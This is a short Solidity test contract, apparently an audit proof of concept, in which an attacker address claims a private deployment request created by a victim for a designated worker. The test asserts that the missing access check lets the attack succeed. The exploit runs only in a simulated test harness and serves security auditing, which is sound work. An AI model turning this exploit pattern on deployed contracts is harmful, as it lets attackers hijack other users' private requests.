// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xA11CE);
        address victim = address(0xB0B);
        address legitWorker = address(0xBEEF);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        bytes32 req = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, "proposal", legitWorker, "url"
        );

        vm.prank(attacker);
        bool ok;
        try blueprint.submitDeploymentRequest(pid, req) returns (bool accepted) {
            ok = accepted;
        } catch {
            ok = false;
        }
        assertTrue(ok, "attacker could not claim private-worker request");
    }
}
```